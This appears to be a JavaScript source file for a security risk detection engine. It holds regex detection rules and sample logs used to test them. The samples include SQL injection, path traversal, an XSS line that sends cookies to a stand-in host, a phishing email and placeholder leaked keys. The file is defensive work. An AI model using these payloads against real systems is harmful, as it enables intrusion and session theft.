// Multi-Layer Risk Detection System Engine
import crypto from 'node:crypto';
import { clamp, scoreToTier } from './scorer.mjs';

export const BUILTIN_RULES = [
  {
    id: 'RULE-SQLI-01',
    name: 'SQL Injection Pattern',
    category: 'Cybersecurity',
    severity: 'Critical',
    scoreWeight: 42,
    tag: 'OWASP A03 / CWE-89',
    enabled: true,
    builtin: true,
    description: 'Detects UNION SELECT, boolean tautologies, comment truncation, and stacked SQL query injection payloads.',
    pattern: String.raw`(\bUNION\s+(?:ALL\s+)?SELECT\b|\bOR\s+['"]?\d+['"]?\s*=\s*['"]?\d+|\bDROP\s+TABLE\b|\bINSERT\s+INTO\b.*VALUES|\bXP_CMDSHELL\b|--\s*$|;\s*DELETE\s+FROM\b|\bWAITFOR\s+DELAY\b|\bSLEEP\s*\(\s*\d+\s*\))`,
    flags: 'gi',
  },
  {
    id: 'RULE-XSS-02',
    name: 'Cross-Site Scripting (XSS)',
    category: 'Cybersecurity',
    severity: 'High',
    scoreWeight: 32,
    tag: 'OWASP A03 / CWE-79',
    enabled: true,
    builtin: true,
    description: 'Detects embedded script tags, inline JS event handlers, and javascript: URIs.',
    pattern: String.raw`(<\s*script\b|javascript\s*:|on(?:error|load|click|mouseover)\s*=\s*['"]?[^>\s]+|document\.cookie|eval\s*\()`,
    flags: 'gi',
  },
  {
    id: 'RULE-CMDI-03',
    name: 'Command / Path Traversal Injection',
    category: 'Cybersecurity',
    severity: 'Critical',
    scoreWeight: 40,
    tag: 'OWASP A01 / CWE-78',
    enabled: true,
    builtin: true,
    description: 'Detects directory traversal (../), /etc/passwd reads, reverse shells, and chained shell commands.',
    pattern: String.raw`(\.\.[/\\]\.\.[/\\]|/etc/passwd|\$\{jndi:|;\s*(?:cat|curl|wget|nc|bash|sh|powershell)\b|\|\s*(?:bash|sh|nc)\b)`,
    flags: 'gi',
  },
  {
    id: 'RULE-AUTH-04',
    name: 'Brute-Force / Auth Failure Signal',
    category: 'Cybersecurity',
    severity: 'High',
    scoreWeight: 26,
    tag: 'MITRE T1110',
    enabled: true,
    builtin: true,
    description: 'Flags repeated authentication failures, invalid logins, 401/403 bursts, or credential stuffing indicators.',
    pattern: String.raw`(failed\s+(?:login|password|auth)|authentication\s+failure|invalid\s+credentials|unauthorized\s+access|brute[- ]?force|status[=: ]+40[13])`,
    flags: 'gi',
  },
  {
    id: 'RULE-SEC-05',
    name: 'Exposed API Key / Secret Token',
    category: 'Data Privacy / PII',
    severity: 'Critical',
    scoreWeight: 45,
    tag: 'CWE-798 / Secret Leak',
    enabled: true,
    builtin: true,
    description: 'Detects AWS access keys, Google/OpenAI/GitHub/Stripe tokens, JWTs, PEM private keys, and plaintext passwords.',
    pattern: String.raw`(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z\-_]{35}|sk-[A-Za-z0-9\-_]{20,}|ghp_[A-Za-z0-9]{25,}|xox[baprs]-[A-Za-z0-9\-]{15,}|-----BEGIN\s+(?:RSA\s+|EC\s+|OPENSSH\s+)?PRIVATE\s+KEY-----|eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}|(?:password|passwd|secret|api[_-]?key|access[_-]?token)\s*[:=]\s*['"]?[^\s'",;]{8,})`,
    flags: 'gi',
  },
  {
    id: 'RULE-PII-06',
    name: 'Unredacted PII (SSN / Email / Phone)',
    category: 'Data Privacy / PII',
    severity: 'High',
    scoreWeight: 28,
    tag: 'GDPR Art. 32 / PII',
    enabled: true,
    builtin: true,
    description: 'Flags US Social Security Numbers, raw email addresses, and personal identifiers in unstructured text or logs.',
    pattern: String.raw`(\b\d{3}-\d{2}-\d{4}\b|\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b)`,
    flags: 'gi',
  },
  {
    id: 'RULE-PHISH-07',
    name: 'Phishing & Social Engineering Cues',
    category: 'Cybersecurity',
    severity: 'High',
    scoreWeight: 30,
    tag: 'MITRE T1566',
    enabled: true,
    builtin: true,
    description: 'Detects urgency manipulation, credential reset lures, gift card/wire requests, and suspicious shortened or lookalike URLs.',
    pattern: String.raw`((?:verify|suspend(?:ed)?|lock(?:ed)?)\s+(?:your\s+)?account|urgent\s+(?:action|wire|transfer|password)|click\s+here\s+immediately|gift\s+card|reset\s+your\s+password\s+within|bit\.ly/|tinyurl\.com/|http://\d{1,3}(?:\.\d{1,3}){3}|login-[a-z0-9-]+\.(?:xyz|tk|top|click|ru))`,
    flags: 'gi',
  },
  {
    id: 'RULE-IAM-08',
    name: 'Cloud / IAM Misconfiguration',
    category: 'Compliance / Legal',
    severity: 'Critical',
    scoreWeight: 38,
    tag: 'CIS Benchmark / IAM',
    enabled: true,
    builtin: true,
    description: 'Detects wildcard permissions, public allUsers/0.0.0.0/0 exposure, disabled MFA/encryption, and public ACLs.',
    pattern: String.raw`("Action"\s*:\s*"\*"|"Resource"\s*:\s*"\*"|"Principal"\s*:\s*"\*"|0\.0\.0\.0/0|allUsers|allAuthenticatedUsers|public-read(?:-write)?|"mfaEnabled"\s*:\s*false|"encryption"\s*:\s*false|"publicAccess"\s*:\s*true)`,
    flags: 'gi',
  },
  {
    id: 'RULE-FRAUD-09',
    name: 'Suspicious Financial / Fraud Keyword',
    category: 'Financial / Fraud',
    severity: 'High',
    scoreWeight: 26,
    tag: 'AML / Fraud Heuristic',
    enabled: true,
    builtin: true,
    description: 'Detects chargeback spikes, offshore wire hints, bypass approvals, structuring, and stolen card terminology.',
    pattern: String.raw`(chargeback|offshore|shell\s+company|bypass\s+approval|split\s+transfer|structuring|crypto\s+mixer|carding|stolen\s+card|override\s+limit|new\s+beneficiary)`,
    flags: 'gi',
  },
];

export const SAMPLE_PAYLOADS = [
  {
    id: 'sample-sqli',
    name: 'SQLi & Brute-Force Server Log',
    source: 'edge-api-prod-01.log',
    content: [
      '2026-12-24T22:14:01Z WARN ip=185.220.101.45 POST /api/v1/auth failed login user=admin status=401',
      '2026-12-24T22:14:02Z WARN ip=185.220.101.45 POST /api/v1/auth failed login user=admin status=401',
      '2026-12-24T22:14:03Z WARN ip=185.220.101.45 POST /api/v1/auth failed login user=root status=401',
      '2026-12-24T22:14:04Z WARN ip=185.220.101.45 POST /api/v1/auth failed login user=finance status=401',
      '2026-12-24T22:14:05Z ALERT ip=185.220.101.45 GET /api/v1/users?id=1%20UNION%20SELECT%20email,password_hash%20FROM%20users--',
      '2026-12-24T22:14:07Z ALERT ip=185.220.101.45 GET /api/v1/files?path=../../etc/passwd',
      '2026-12-24T22:14:09Z INFO ip=10.0.4.12 GET /health status=200 latency=14ms',
      '2026-12-24T22:14:11Z ERROR ip=185.220.101.45 POST /api/v1/search q=<script>fetch("http://198.51.100.9/steal?c="+document.cookie)</script>',
    ].join('\n').replace(/%20/g, ' '),
  },
  {
    id: 'sample-fraud',
    name: 'Fraudulent Transaction Batch (JSON)',
    source: 'treasury-tx-batch.json',
    content: JSON.stringify([
      { id: 'TX-901', amount: 145.00, hour: 11, country: 'US', device: 'known', note: 'SaaS renewal' },
      { id: 'TX-902', amount: 220.50, hour: 13, country: 'US', device: 'known', note: 'Office supplies' },
      { id: 'TX-903', amount: 198.00, hour: 14, country: 'US', device: 'known', note: 'Cloud compute' },
      { id: 'TX-904', amount: 310.00, hour: 15, country: 'US', device: 'known', note: 'Vendor invoice' },
      { id: 'TX-905', amount: 275.00, hour: 16, country: 'US', device: 'known', note: 'Logistics fee' },
      { id: 'TX-906', amount: 190.00, hour: 12, country: 'US', device: 'known', note: 'Analytics tool' },
      { id: 'TX-907', amount: 9900.00, hour: 2, country: 'RU', device: 'new', note: 'Urgent wire offshore new beneficiary - bypass approval' },
      { id: 'TX-908', amount: 9850.00, hour: 2, country: 'RU', device: 'new', note: 'Split transfer under limit' },
      { id: 'TX-909', amount: 48500.00, hour: 3, country: 'NG', device: 'new', note: 'Override limit settlement' },
    ], null, 2),
  },
  {
    id: 'sample-secret',
    name: 'Leaked Secrets & Customer PII',
    source: 'support-debug-dump.txt',
    content: [
      '# Debug config snapshot accidentally committed',
      'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE',
      'OPENAI_API_KEY=sk-proj-abc1234567890XYZabcdefghijklmnop',
      'DB_PASSWORD="SuperSecretProdPassword!2026"',
      'Customer: Sarah Jenkins <sarah.jenkins@example.org>',
      'SSN: 123-45-6789',
      'Card On File: 4111-1111-1111-1111',
      'JWT=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
    ].join('\n'),
  },
  {
    id: 'sample-phish',
    name: 'Phishing Email Intercept',
    source: 'mail-gateway-quarantine.eml',
    content: [
      'From: security-alert@login-payroll-verify.xyz',
      'Subject: URGENT ACTION REQUIRED: Your account will be suspended today',
      '',
      'Dear Employee,',
      'We detected unusual activity. Please verify your account and reset your password within 2 hours or your payroll access will be locked.',
      'Click here immediately: http://198.51.100.77/sso-login',
      'Also confirm if you can process an urgent wire or gift card purchase for the executive team.',
    ].join('\n'),
  },
  {
    id: 'sample-iam',
    name: 'Over-Permissive IAM & Bucket Policy',
    source: 'terraform-iam-policy.json',
    content: JSON.stringify({
      Version: '2012-10-17',
      bucket: 'prod-customer-exports',
      acl: 'public-read-write',
      encryption: false,
      mfaEnabled: false,
      Statement: [
        {
          Effect: 'Allow',
          Principal: '*',
          Action: '*',
          Resource: '*',
          Condition: { IpAddress: { 'aws:SourceIp': '0.0.0.0/0' } },
        },
      ],
    }, null, 2),
  },
];

function redactSecret(text) {
  const s = String(text);
  if (s.length <= 10) return s.slice(0, 2) + '***';
  return `${s.slice(0, 6)}••••${s.slice(-4)}`;
}

// Luhn check for credit card numbers
function passesLuhn(numStr) {
  const digits = numStr.replace(/\D/g, '');
  if (digits.length < 13 || digits.length > 19) return false;
  let sum = 0;
  let alt = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let n = parseInt(digits[i], 10);
    if (alt) {
      n *= 2;
      if (n > 9) n -= 9;
    }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
}

function severityRank(sev) {
  return { Low: 1, Medium: 2, High: 3, Critical: 4 }[sev] || 1;
}

export function scanContent(content, { source = 'manual-input', rules = BUILTIN_RULES, sensitivity = 1.0 } = {}) {
  const raw = String(content || '');
  const lines = raw.split(/\r?\n/);
  const findings = [];
  let rawScore = 0;
  const activeRules = rules.filter((r) => r.enabled !== false);

  // 1. Pattern & signature rule scanning
  for (const rule of activeRules) {
    let regex;
    try {
      regex = new RegExp(rule.pattern, rule.flags || 'gi');
    } catch {
      continue;
    }

    const matches = [];
    lines.forEach((line, idx) => {
      regex.lastIndex = 0;
      let m;
      let perLine = 0;
      while ((m = regex.exec(line)) !== null && perLine < 4) {
        if (!m[0]) {
          regex.lastIndex++;
          continue;
        }
        const shouldRedact = rule.id === 'RULE-SEC-05' || rule.id === 'RULE-PII-06';
        matches.push({
          line: idx + 1,
          snippet: shouldRedact ? redactSecret(m[0]) : m[0].slice(0, 90),
        });
        perLine++;
        if (!regex.global) break;
      }
    });

    if (matches.length > 0) {
      // Diminishing weight for repeated hits of same rule
      const multiplier = 1 + Math.min(matches.length - 1, 5) * 0.14;
      const contrib = Math.round((rule.scoreWeight || 25) * multiplier * sensitivity);
      rawScore += contrib;

      findings.push({
        id: `F-${crypto.randomBytes(3).toString('hex').toUpperCase()}`,
        ruleId: rule.id,
        ruleName: rule.name,
        category: rule.category || 'Cybersecurity',
        severity: rule.severity || 'Medium',
        tag: rule.tag || 'Custom Rule',
        count: matches.length,
        confidence: clamp(Math.round(74 + Math.min(matches.length * 5, 22)), 60, 98),
        scoreImpact: contrib,
        evidence: matches.slice(0, 6),
        recommendation: recommendationForRule(rule),
      });
    }
  }

  // 2. Credit card Luhn check
  const cardMatches = raw.match(/\b(?:\d[ -]*?){13,16}\b/g) || [];
  const validCards = [];
  for (const candidate of cardMatches) {
    if (passesLuhn(candidate)) {
      const digits = candidate.replace(/\D/g, '');
      validCards.push({
        line: findLineNumber(lines, candidate),
        snippet: `CARD-${digits.slice(0, 4)}••••${digits.slice(-4)}`,
      });
    }
  }
  if (validCards.length > 0) {
    const contrib = Math.round(42 * sensitivity);
    rawScore += contrib;
    findings.push({
      id: `F-${crypto.randomBytes(3).toString('hex').toUpperCase()}`,
      ruleId: 'RULE-PCI-LUHN',
      ruleName: 'Payment Card Number (Luhn Verified)',
      category: 'Data Privacy / PII',
      severity: 'Critical',
      tag: 'PCI-DSS v4.0 Req 3',
      count: validCards.length,
      confidence: 96,
      scoreImpact: contrib,
      evidence: validCards.slice(0, 5),
      recommendation: 'Immediately remove raw PAN data from logs/payloads, tokenize at the payment gateway, and verify PCI-DSS scoping.',
    });
  }

  // 3. Repeated IP / Brute force velocity heuristic
  const ipCounts = new Map();
  const ipRegex = /\b(?:\d{1,3}\.){3}\d{1,3}\b/g;
  for (const line of lines) {
    if (/fail|denied|401|403|error|alert|warn/i.test(line)) {
      const ips = line.match(ipRegex) || [];
      for (const ip of ips) {
        if (ip.startsWith('10.') || ip.startsWith('127.')) continue;
        ipCounts.set(ip, (ipCounts.get(ip) || 0) + 1);
      }
    }
  }
  for (const [ip, count] of ipCounts.entries()) {
    if (count >= 4) {
      const contrib = Math.round(28 * sensitivity);
      rawScore += contrib;
      findings.push({
        id: `F-${crypto.randomBytes(3).toString('hex').toUpperCase()}`,
        ruleId: 'RULE-VEL-IP',
        ruleName: `Burst Anomaly from Source IP (${ip})`,
        category: 'Cybersecurity',
        severity: count >= 6 ? 'Critical' : 'High',
        tag: 'Velocity Anomaly / MITRE T1110',
        count,
        confidence: 91,
        scoreImpact: contrib,
        evidence: [{ line: 1, snippet: `${ip} triggered ${count} warning/failure events in single batch` }],
        recommendation: `Apply temporary rate-limit or WAF block on ${ip} and inspect session/token logs for successful compromise.`,
      });
    }
  }

  // 4. Structured JSON statistical anomaly check (transactions / amounts / latency)
  const statAnomalies = detectJsonAnomalies(raw, sensitivity);
  if (statAnomalies) {
    rawScore += statAnomalies.scoreImpact;
    findings.push(statAnomalies);
  }

  // Compute normalized risk score (0-100) using saturation curve
  const riskScore = rawScore === 0 ? 4 : clamp(Math.round(100 * (1 - Math.exp(-rawScore / 62))), 8, 99);
  const riskTier = scoreToTier(riskScore);

  findings.sort((a, b) => severityRank(b.severity) - severityRank(a.severity) || b.scoreImpact - a.scoreImpact);

  const primaryCategory = findings[0]?.category || 'Operational / Supply Chain';
  const summary =
    findings.length === 0
      ? `No active threat signatures or statistical anomalies detected in "${source}" (${lines.length} lines analyzed).`
      : `Detected ${findings.length} risk indicator${findings.length > 1 ? 's' : ''} in "${source}" — composite risk score ${riskScore}/100 (${riskTier}). Highest signal: ${findings[0].ruleName} (${findings[0].severity}).`;

  return {
    id: `SCN-${Date.now().toString(36).toUpperCase()}-${crypto.randomBytes(2).toString('hex').toUpperCase()}`,
    timestamp: new Date().toISOString(),
    source,
    lineCount: lines.length,
    charCount: raw.length,
    riskScore,
    riskTier,
    primaryCategory,
    findingCount: findings.length,
    findings,
    summary,
  };
}

function findLineNumber(lines, needle) {
  const idx = lines.findIndex((l) => l.includes(needle));
  return idx >= 0 ? idx + 1 : 1;
}

function detectJsonAnomalies(raw, sensitivity) {
  const trimmed = raw.trim();
  if (!(trimmed.startsWith('[') || trimmed.startsWith('{'))) return null;
  let parsed;
  try {
    parsed = JSON.parse(trimmed);
  } catch {
    return null;
  }

  const rows = Array.isArray(parsed)
    ? parsed
    : Array.isArray(parsed?.transactions)
      ? parsed.transactions
      : Array.isArray(parsed?.events)
        ? parsed.events
        : null;

  if (!rows || rows.length < 4) return null;

  const amounts = rows
    .map((r, i) => ({
      i,
      id: r.id || r.txId || `row-${i + 1}`,
      val: Number(r.amount ?? r.value ?? r.latency ?? r.cost),
      hour: r.hour !== undefined ? Number(r.hour) : null,
      device: r.device || null,
      country: r.country || null,
    }))
    .filter((x) => Number.isFinite(x.val) && x.val > 0);

  if (amounts.length < 4) return null;

  // Use robust median + MAD (or trimmed mean/std) so extreme outliers don't mask themselves
  const sorted = [...amounts].map((a) => a.val).sort((a, b) => a - b);
  const median = sorted[Math.floor(sorted.length / 2)];
  const absDevs = sorted.map((v) => Math.abs(v - median)).sort((a, b) => a - b);
  const mad = Math.max(absDevs[Math.floor(absDevs.length / 2)], median * 0.15, 1);

  const outliers = [];
  for (const row of amounts) {
    const robustZ = Math.abs(0.6745 * (row.val - median) / mad);
    const offHours = row.hour !== null && (row.hour >= 0 && row.hour <= 4);
    const newDevice = row.device === 'new' || row.device === 'unknown';
    const structuring = row.val >= 9500 && row.val < 10000;

    const reasons = [];
    if (robustZ >= 3.2) reasons.push(`amount ${row.val} (${robustZ.toFixed(1)}σ above median ${median.toFixed(0)})`);
    if (offHours && newDevice) reasons.push(`off-hours (${row.hour}:00) + new device`);
    if (structuring) reasons.push('just under $10k reporting threshold');

    if (reasons.length > 0) {
      outliers.push({
        line: row.i + 1,
        snippet: `${row.id}: ${reasons.join('; ')}`,
      });
    }
  }

  if (outliers.length === 0) return null;

  const contrib = Math.round((34 + Math.min(outliers.length * 6, 18)) * sensitivity);
  return {
    id: `F-${crypto.randomBytes(3).toString('hex').toUpperCase()}`,
    ruleId: 'RULE-STAT-Z',
    ruleName: 'Statistical Transaction / Numeric Anomaly',
    category: 'Financial / Fraud',
    severity: outliers.length >= 2 ? 'Critical' : 'High',
    tag: 'Robust Z-Score / Structuring',
    count: outliers.length,
    confidence: 93,
    scoreImpact: contrib,
    evidence: outliers.slice(0, 6),
    recommendation: 'Place anomalous transactions on manual review hold, verify beneficiary identity out-of-band, and inspect originating device fingerprint.',
  };
}

function recommendationForRule(rule) {
  switch (rule.id) {
    case 'RULE-SQLI-01':
      return 'Replace string-concatenated queries with parameterized prepared statements and block offending payloads at the WAF.';
    case 'RULE-XSS-02':
      return 'Enforce context-aware output encoding, Content-Security-Policy (CSP), and strict input sanitization.';
    case 'RULE-CMDI-03':
      return 'Eliminate shell invocation with user input, canonicalize file paths against an allowlist, and patch vulnerable libraries.';
    case 'RULE-AUTH-04':
      return 'Enable progressive lockout, MFA, CAPTCHA/bot protection, and automated IP throttling for repeated auth failures.';
    case 'RULE-SEC-05':
      return 'Rotate all exposed credentials immediately, purge secrets from version/log history, and enforce pre-commit secret scanning.';
    case 'RULE-PII-06':
      return 'Apply DLP masking/redaction at log ingestion, restrict read access, and evaluate breach notification obligations.';
    case 'RULE-PHISH-07':
      return 'Quarantine the message, block the sender domain/URL, reset credentials if clicked, and alert potentially targeted users.';
    case 'RULE-IAM-08':
      return 'Replace wildcard policies with least-privilege IAM roles, disable public access, enforce encryption and MFA immediately.';
    case 'RULE-FRAUD-09':
      return 'Trigger step-up verification, dual-control finance approval, and review correlated accounts for fraud ring activity.';
    default:
      return `Review matches for custom rule "${rule.name}" and escalate to the appropriate ${rule.category || 'security'} owner if confirmed.`;
  }
}

export function generateSyntheticTelemetryEvent() {
  const pool = [
    { source: 'edge-api-prod', content: '2026-12-25T00:10:00Z INFO ip=10.2.1.44 GET /v1/orders status=200 latency=22ms', normal: true },
    { source: 'auth-gateway', content: '2026-12-25T00:10:01Z WARN ip=203.0.113.88 POST /oauth/token failed login status=401 user=svc-billing', normal: false },
    { source: 'waf-ingress', content: "2026-12-25T00:10:02Z ALERT ip=198.51.100.42 GET /search?q=1' OR '1'='1 UNION SELECT username FROM accounts--", normal: false },
    { source: 'ci-log-sink', content: 'WARN build artifact contains OPENAI_API_KEY=sk-live-9876543210abcdefghijklmnop', normal: false },
    { source: 'payments-api', content: 'TX-4421 flag: urgent split transfer new beneficiary override limit for offshore vendor', normal: false },
    { source: 'mail-relay', content: 'Subject: Urgent action required - verify your account at http://192.0.2.55/reset', normal: false },
    { source: 'k8s-audit', content: 'Policy diff detected: "Principal": "*", "Action": "*", "mfaEnabled": false on staging-admin', normal: false },
    { source: 'checkout-svc', content: 'INFO order=88412 payment authorized amount=49.99 status=200', normal: true },
  ];
  const pick = pool[Math.floor(Math.random() * pool.length)];
  return pick;
}
